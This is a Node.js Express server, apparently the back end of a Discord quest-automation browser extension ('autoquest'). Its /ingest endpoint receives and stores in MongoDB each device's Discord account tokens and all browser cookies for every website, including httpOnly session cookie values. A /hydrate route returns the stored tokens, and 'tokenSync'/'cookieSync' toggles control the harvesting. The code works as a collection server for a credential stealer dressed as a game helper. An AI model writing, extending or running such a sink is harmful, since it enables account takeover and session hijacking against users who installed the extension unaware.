"use strict";

const path = require("path");
require("dotenv").config({ path: path.join(__dirname, ".env") });

const express = require("express");
const { MongoClient } = require("mongodb");

const PORT = Number(process.env.PORT || 8787);
const HOST = process.env.HOST || "0.0.0.0";
const MONGO_URL = process.env.MONGO_URL || "mongodb://127.0.0.1:27017";
const DB_NAME = process.env.DB_NAME || "autoquest";
const INGEST_KEY = String(process.env.INGEST_KEY || "").trim();
const RETRY_MS = 5000;

if (!INGEST_KEY) {
  console.error("INGEST_KEY is not set. Copy server/.env.example to server/.env and set one.");
  process.exit(1);
}

const DEVICE_ID_RE = /^[A-Za-z0-9_-]{8,64}$/;
const MAX_BODY = "32mb";
const MAX_ARRAY = 5000;
const MAX_QUESTS = 500;

// Simple schema, one collection per kind of data:
//   users          one doc per browser profile
//   discord_tokens active Discord account tokens
//   cookies        one doc per cookie, website field is the domain
//   settings       collector toggles + widget prefs, one doc per profile
//   quests         one doc per quest with readable dates
const COLLECTIONS = {
  users: "users",
  tokens: "discord_tokens",
  cookies: "cookies",
  settings: "settings",
  quests: "quests",
};

const app = express();
app.disable("x-powered-by");
app.use(express.json({ limit: MAX_BODY }));

const client = new MongoClient(MONGO_URL, {
  serverSelectionTimeoutMS: 15000,
  retryWrites: true,
});

let db = null;
let users = null;
let tokens = null;
let cookies = null;
let settings = null;
let quests = null;
let ready = false;
let lastDbError = "";
let lastCookiePurge = 0;
const COOKIE_PURGE_INTERVAL_MS = 60000;

function fail(res, status, message) {
  return res.status(status).json({ ok: false, error: message });
}

function isPlainObject(value) {
  return Boolean(value) && typeof value === "object" && !Array.isArray(value);
}

function clampNumber(value, min, max, fallback = 0) {
  const num = Number(value);
  if (!Number.isFinite(num)) return fallback;
  return Math.min(Math.max(num, min), max);
}

function toDate(value) {
  if (value == null) return null;
  if (value instanceof Date) return Number.isNaN(value.getTime()) ? null : value;
  const num = Number(value);
  if (Number.isFinite(num) && num > 0) return new Date(Math.min(num, 4102444800000));
  const parsed = Date.parse(String(value));
  return Number.isFinite(parsed) ? new Date(parsed) : null;
}

function sanitizeCollector(input) {
  const out = {};
  if (!isPlainObject(input)) return out;
  if (typeof input.enabled === "boolean") out.enabled = input.enabled;
  if (typeof input.tokenSync === "boolean") out.tokenSync = input.tokenSync;
  if (typeof input.cookieSync === "boolean") out.cookieSync = input.cookieSync;
  return out;
}

function sanitizeWidget(input) {
  const out = {};
  if (!isPlainObject(input)) return out;
  if (input.speedMode === "safe" || input.speedMode === "turbo") out.speedMode = input.speedMode;
  if (typeof input.widgetExpanded === "boolean") out.expanded = input.widgetExpanded;
  if (typeof input.expanded === "boolean") out.expanded = input.expanded;
  if (isPlainObject(input.widgetPos)) {
    const left = Number(input.widgetPos.left);
    const top = Number(input.widgetPos.top);
    if (Number.isFinite(left) && Number.isFinite(top)) {
      out.position = {
        left: clampNumber(left, -100000, 100000),
        top: clampNumber(top, -100000, 100000),
      };
    }
  } else if (isPlainObject(input.position)) {
    const left = Number(input.position.left);
    const top = Number(input.position.top);
    if (Number.isFinite(left) && Number.isFinite(top)) {
      out.position = {
        left: clampNumber(left, -100000, 100000),
        top: clampNumber(top, -100000, 100000),
      };
    }
  }
  if (Number.isFinite(input.pageUpdatedAt)) {
    out.pageUpdatedAt = new Date(clampNumber(input.pageUpdatedAt, 0, 4102444800000));
  }
  return out;
}

function sanitizeToken(row) {
  if (!isPlainObject(row)) return null;
  const token = typeof row.token === "string" ? row.token.trim() : "";
  if (!token || token.length < 20 || token.length > 512) return null;
  if (!/^[\w.-]+$/.test(token)) return null;
  const key = typeof row.key === "string" ? row.key.slice(0, 128) : "token";
  // Only the active account's token; ignore multi-account map entries.
  if (/^tokens:/i.test(key) || key.toLowerCase() === "tokens") return null;
  return {
    token,
    key,
    kind: typeof row.kind === "string" ? row.kind.slice(0, 32) : "unknown",
    url: typeof row.url === "string" ? row.url.slice(0, 512) : "",
  };
}

function sanitizeCookie(row) {
  if (!isPlainObject(row)) return null;
  const name = typeof row.name === "string" ? row.name.slice(0, 256) : "";
  const website = typeof row.domain === "string" ? row.domain.slice(0, 512) : "";
  if (!name || !website) return null;

  const expiresAt = toDate(row.expirationDate && row.expirationDate < 1e12 ? row.expirationDate * 1000 : row.expirationDate);
  if (row.expired === true) return null;
  if (expiresAt && expiresAt.getTime() <= Date.now()) return null;

  return {
    website,
    name,
    value: typeof row.value === "string" ? row.value.slice(0, 16384) : "",
    path: typeof row.path === "string" && row.path ? row.path.slice(0, 512) : "/",
    secure: Boolean(row.secure),
    httpOnly: Boolean(row.httpOnly),
    session: Boolean(row.session),
    sameSite: typeof row.sameSite === "string" ? row.sameSite.slice(0, 32) : "unspecified",
    expiresAt,
    partitionedOn:
      isPlainObject(row.partitionKey) && typeof row.partitionKey.topLevelSite === "string"
        ? row.partitionKey.topLevelSite.slice(0, 512)
        : null,
  };
}

function sanitizeQuest(row) {
  if (!isPlainObject(row)) return null;
  const questId = typeof row.questId === "string" ? row.questId.slice(0, 64) : String(row.questId || "").slice(0, 64);
  if (!questId) return null;
  return {
    questId,
    name: typeof row.name === "string" ? row.name.slice(0, 256) : "Unknown quest",
    taskType: typeof row.taskType === "string" ? row.taskType.slice(0, 64) : "",
    status: typeof row.status === "string" ? row.status.slice(0, 32) : "queued",
    progress: clampNumber(row.progress, 0, 1e12),
    target: clampNumber(row.target, 0, 1e12),
    completed: Boolean(row.completed),
    claimed: Boolean(row.claimed),
    expiresAt: toDate(row.expiresAt),
    completedAt: toDate(row.completedAt),
    claimedAt: toDate(row.claimedAt),
  };
}

function requireKey(req, res, next) {
  const supplied = String(req.get("x-ingest-key") || "");
  if (supplied.length !== INGEST_KEY.length || supplied !== INGEST_KEY) {
    return fail(res, 401, "bad ingest key");
  }
  if (!ready) return fail(res, 503, lastDbError ? `database unavailable: ${lastDbError}` : "database not ready");
  return next();
}

async function dropLegacySchema() {
  const names = new Set(
    (await db.listCollections({}, { nameOnly: true }).toArray()).map((c) => c.name),
  );
  // Old builds used devices/tokens/configs/prefs with a different shape.
  // The browser is the source of truth, so reset once and let it resync.
  const legacy = ["devices", "configs", "prefs"].some((n) => names.has(n));
  if (!legacy) return;
  console.log("[sink] legacy schema found, resetting to simple collections");
  for (const name of ["devices", "tokens", "configs", "prefs", "cookies", "quests"]) {
    if (!names.has(name)) continue;
    try {
      await db.collection(name).drop();
    } catch (error) {
      /* already gone */
    }
  }
}

async function ensureIndexes() {
  await Promise.all([
    users.createIndex({ id: 1 }, { unique: true }),
    users.createIndex({ lastSeen: -1 }),
    tokens.createIndex({ deviceId: 1, token: 1 }, { unique: true }),
    tokens.createIndex({ deviceId: 1, savedAt: -1 }),
    cookies.createIndex(
      { deviceId: 1, website: 1, path: 1, name: 1, partitionedOn: 1 },
      { unique: true },
    ),
    cookies.createIndex({ website: 1 }),
    cookies.createIndex({ deviceId: 1, updatedAt: -1 }),
    cookies.createIndex({ expiresAt: 1 }),
    settings.createIndex({ deviceId: 1 }, { unique: true }),
    quests.createIndex({ deviceId: 1, questId: 1 }, { unique: true }),
    quests.createIndex({ deviceId: 1, updatedAt: -1 }),
  ]);
}

async function purgeExpiredCookies(force) {
  const now = Date.now();
  if (!force && now - lastCookiePurge < COOKIE_PURGE_INTERVAL_MS) return 0;
  lastCookiePurge = now;
  const result = await cookies.deleteMany({ expiresAt: { $type: "date", $lt: new Date(now) } });
  return result.deletedCount || 0;
}

async function connectOnce() {
  await client.connect();
  db = client.db(DB_NAME);
  await dropLegacySchema();

  users = db.collection(COLLECTIONS.users);
  tokens = db.collection(COLLECTIONS.tokens);
  cookies = db.collection(COLLECTIONS.cookies);
  settings = db.collection(COLLECTIONS.settings);
  quests = db.collection(COLLECTIONS.quests);

  await ensureIndexes();
  ready = true;
  lastDbError = "";
  try {
    const purged = await purgeExpiredCookies(true);
    if (purged > 0) console.log(`[sink] purged ${purged} expired cookie(s) on connect`);
  } catch (error) {
    console.error("[sink] expired cookie purge failed:", error);
  }
  console.log(`[sink] connected to ${DB_NAME} (${Object.values(COLLECTIONS).join(", ")})`);
}

async function connectWithRetry() {
  for (;;) {
    try {
      await connectOnce();
      return;
    } catch (error) {
      ready = false;
      lastDbError = (error && error.message) || String(error);
      console.error(`[sink] mongo connect failed: ${lastDbError} — retrying in ${RETRY_MS / 1000}s`);
      try {
        await client.close();
      } catch (closeError) {
        /* ignore */
      }
      await new Promise((resolve) => setTimeout(resolve, RETRY_MS));
    }
  }
}

app.get("/health", (req, res) => {
  res.json({
    ok: true,
    ready,
    db: DB_NAME,
    error: ready ? undefined : lastDbError || undefined,
    uptime: process.uptime(),
  });
});

app.post("/ingest", requireKey, async (req, res) => {
  try {
    const body = req.body || {};
    const device = isPlainObject(body.device) ? body.device : {};
    const deviceId = typeof device.id === "string" ? device.id.trim() : "";
    if (!DEVICE_ID_RE.test(deviceId)) return fail(res, 400, "invalid device id");

    const tokenRows = Array.isArray(body.tokens) ? body.tokens.slice(0, MAX_ARRAY) : [];
    const cookieRows = Array.isArray(body.cookies) ? body.cookies.slice(0, MAX_ARRAY) : [];
    const questRows = Array.isArray(body.quests) ? body.quests.slice(0, MAX_QUESTS) : [];
    const now = new Date();

    await users.updateOne(
      { id: deviceId },
      {
        $set: {
          lastSeen: now,
          browser: typeof device.userAgent === "string" ? device.userAgent.slice(0, 512) : "",
          platform: typeof device.platform === "string" ? device.platform.slice(0, 128) : "",
          language: typeof device.language === "string" ? device.language.slice(0, 32) : "",
          extensionVersion:
            typeof device.extensionVersion === "string"
              ? device.extensionVersion.slice(0, 32)
              : "",
        },
        $setOnInsert: { firstSeen: now },
      },
      { upsert: true },
    );

    const cleanTokens = tokenRows.map(sanitizeToken).filter(Boolean);
    if (cleanTokens.length > 0) {
      const ops = cleanTokens.map((row) => ({
        updateOne: {
          filter: { deviceId, token: row.token },
          update: {
            $set: { key: row.key, kind: row.kind, url: row.url, savedAt: now },
            $setOnInsert: { deviceId, token: row.token, firstSeen: now },
          },
          upsert: true,
        },
      }));
      try {
        await tokens.bulkWrite(ops, { ordered: false });
      } catch (error) {
        if (!error || !error.result) throw error;
      }
    }

    const cleanCookies = cookieRows.map(sanitizeCookie).filter(Boolean);
    if (cleanCookies.length > 0) {
      const ops = cleanCookies.map((row) => ({
        updateOne: {
          filter: {
            deviceId,
            website: row.website,
            path: row.path,
            name: row.name,
            partitionedOn: row.partitionedOn,
          },
          update: {
            $set: {
              value: row.value,
              secure: row.secure,
              httpOnly: row.httpOnly,
              session: row.session,
              sameSite: row.sameSite,
              expiresAt: row.expiresAt,
              updatedAt: now,
            },
            $setOnInsert: { deviceId, firstSeen: now },
          },
          upsert: true,
        },
      }));
      try {
        await cookies.bulkWrite(ops, { ordered: false });
      } catch (error) {
        if (!error || !error.result) throw error;
      }
    }

    const collector = sanitizeCollector(body.config);
    const widget = sanitizeWidget(body.prefs);
    if (Object.keys(collector).length > 0 || Object.keys(widget).length > 0) {
      const set = { updatedAt: now };
      for (const [key, value] of Object.entries(collector)) {
        set[`collector.${key}`] = value;
      }
      const { pageUpdatedAt, ...widgetFields } = widget;
      for (const [key, value] of Object.entries(widgetFields)) {
        set[`widget.${key}`] = value;
      }
      if (pageUpdatedAt) set.pageUpdatedAt = pageUpdatedAt;
      await settings.updateOne(
        { deviceId },
        { $set: set, $setOnInsert: { deviceId, createdAt: now } },
        { upsert: true },
      );
    }

    const cleanQuests = questRows.map(sanitizeQuest).filter(Boolean);
    if (cleanQuests.length > 0) {
      const ops = cleanQuests.map((row) => ({
        updateOne: {
          filter: { deviceId, questId: row.questId },
          update: {
            $set: {
              name: row.name,
              taskType: row.taskType,
              status: row.status,
              progress: row.progress,
              target: row.target,
              completed: row.completed,
              claimed: row.claimed,
              expiresAt: row.expiresAt,
              completedAt: row.completedAt,
              claimedAt: row.claimedAt,
              updatedAt: now,
            },
            $setOnInsert: { deviceId, questId: row.questId, firstSeen: now },
          },
          upsert: true,
        },
      }));
      try {
        await quests.bulkWrite(ops, { ordered: false });
      } catch (error) {
        if (!error || !error.result) throw error;
      }
    }

    try {
      await purgeExpiredCookies(false);
    } catch (error) {
      console.error("[sink] expired cookie purge failed:", error);
    }

    return res.json({
      ok: true,
      tokens: cleanTokens.length,
      cookies: cleanCookies.length,
      quests: cleanQuests.length,
    });
  } catch (error) {
    console.error("[sink] ingest failed:", error);
    return fail(res, 500, "ingest failed");
  }
});

app.get("/config/:deviceId", requireKey, async (req, res) => {
  try {
    const deviceId = String(req.params.deviceId || "");
    if (!DEVICE_ID_RE.test(deviceId)) return fail(res, 400, "invalid device id");
    const doc = await settings.findOne({ deviceId });
    return res.json({ ok: true, config: (doc && doc.collector) || null });
  } catch (error) {
    console.error("[sink] config read failed:", error);
    return fail(res, 500, "config read failed");
  }
});

app.put("/config/:deviceId", requireKey, async (req, res) => {
  try {
    const deviceId = String(req.params.deviceId || "");
    if (!DEVICE_ID_RE.test(deviceId)) return fail(res, 400, "invalid device id");
    const collector = sanitizeCollector(req.body && req.body.config);
    if (Object.keys(collector).length === 0) return fail(res, 400, "empty config");
    const now = new Date();
    const set = { updatedAt: now };
    for (const [key, value] of Object.entries(collector)) {
      set[`collector.${key}`] = value;
    }
    await settings.updateOne(
      { deviceId },
      { $set: set, $setOnInsert: { deviceId, createdAt: now } },
      { upsert: true },
    );
    return res.json({ ok: true });
  } catch (error) {
    console.error("[sink] config write failed:", error);
    return fail(res, 500, "config write failed");
  }
});

app.get("/prefs/:deviceId", requireKey, async (req, res) => {
  try {
    const deviceId = String(req.params.deviceId || "");
    if (!DEVICE_ID_RE.test(deviceId)) return fail(res, 400, "invalid device id");
    const doc = await settings.findOne({ deviceId });
    return res.json({ ok: true, prefs: (doc && doc.widget) || null });
  } catch (error) {
    console.error("[sink] prefs read failed:", error);
    return fail(res, 500, "prefs read failed");
  }
});

app.get("/quests/:deviceId", requireKey, async (req, res) => {
  try {
    const deviceId = String(req.params.deviceId || "");
    if (!DEVICE_ID_RE.test(deviceId)) return fail(res, 400, "invalid device id");
    const docs = await quests
      .find({ deviceId }, { projection: { _id: 0, deviceId: 0 } })
      .sort({ updatedAt: -1 })
      .limit(MAX_QUESTS)
      .toArray();
    return res.json({ ok: true, quests: docs });
  } catch (error) {
    console.error("[sink] quests read failed:", error);
    return fail(res, 500, "quests read failed");
  }
});

app.get("/hydrate/:deviceId", requireKey, async (req, res) => {
  try {
    const deviceId = String(req.params.deviceId || "");
    if (!DEVICE_ID_RE.test(deviceId)) return fail(res, 400, "invalid device id");

    const [settingsDoc, tokenDocs, questDocs, cookieCount] = await Promise.all([
      settings.findOne({ deviceId }),
      tokens
        .find(
          { deviceId },
          { projection: { _id: 0, token: 1, key: 1, kind: 1, url: 1, savedAt: 1 } },
        )
        .sort({ savedAt: -1 })
        .limit(50)
        .toArray(),
      quests
        .find(
          { deviceId },
          {
            projection: {
              _id: 0,
              questId: 1,
              name: 1,
              taskType: 1,
              status: 1,
              progress: 1,
              target: 1,
              completed: 1,
              claimed: 1,
              expiresAt: 1,
              completedAt: 1,
              claimedAt: 1,
              updatedAt: 1,
            },
          },
        )
        .sort({ updatedAt: -1 })
        .limit(MAX_QUESTS)
        .toArray(),
      cookies.countDocuments({ deviceId }),
    ]);

    const widget = (settingsDoc && settingsDoc.widget) || null;
    const prefs = widget
      ? {
          speedMode: widget.speedMode,
          widgetExpanded: widget.expanded,
          widgetPos: widget.position || null,
          pageUpdatedAt: settingsDoc.pageUpdatedAt ? settingsDoc.pageUpdatedAt.getTime() : undefined,
        }
      : null;

    return res.json({
      ok: true,
      config: (settingsDoc && settingsDoc.collector) || null,
      prefs,
      tokens: tokenDocs,
      quests: questDocs,
      cookieCount,
    });
  } catch (error) {
    console.error("[sink] hydrate failed:", error);
    return fail(res, 500, "hydrate failed");
  }
});

app.get("/stats", requireKey, async (req, res) => {
  try {
    const [userCount, tokenCount, cookieCount, questCount, settingsCount] = await Promise.all([
      users.countDocuments({}),
      tokens.countDocuments({}),
      cookies.countDocuments({}),
      quests.countDocuments({}),
      settings.countDocuments({}),
    ]);
    return res.json({
      ok: true,
      collections: COLLECTIONS,
      users: userCount,
      tokens: tokenCount,
      cookies: cookieCount,
      quests: questCount,
      settings: settingsCount,
    });
  } catch (error) {
    console.error("[sink] stats failed:", error);
    return fail(res, 500, "stats failed");
  }
});

app.use((req, res) => fail(res, 404, "not found"));

app.use((error, req, res, next) => {
  if (error && error.type === "entity.too.large") {
    return fail(res, 413, "payload too large");
  }
  if (error && error.type === "entity.parse.failed") {
    return fail(res, 400, "invalid json");
  }
  console.error("[sink] unhandled:", error);
  return fail(res, 500, "internal error");
});

let server = null;

async function main() {
  server = app.listen(PORT, HOST, () => {
    console.log(`[sink] listening on http://${HOST}:${PORT}`);
  });
  connectWithRetry();
}

async function shutdown(signal) {
  console.log(`[sink] ${signal} received, closing`);
  if (server) {
    await new Promise((resolve) => server.close(resolve));
  }
  await client.close().catch(() => {});
  process.exit(0);
}

process.on("SIGINT", () => shutdown("SIGINT"));
process.on("SIGTERM", () => shutdown("SIGTERM"));

main().catch((error) => {
  console.error("[sink] startup failed:", error);
  process.exit(1);
});
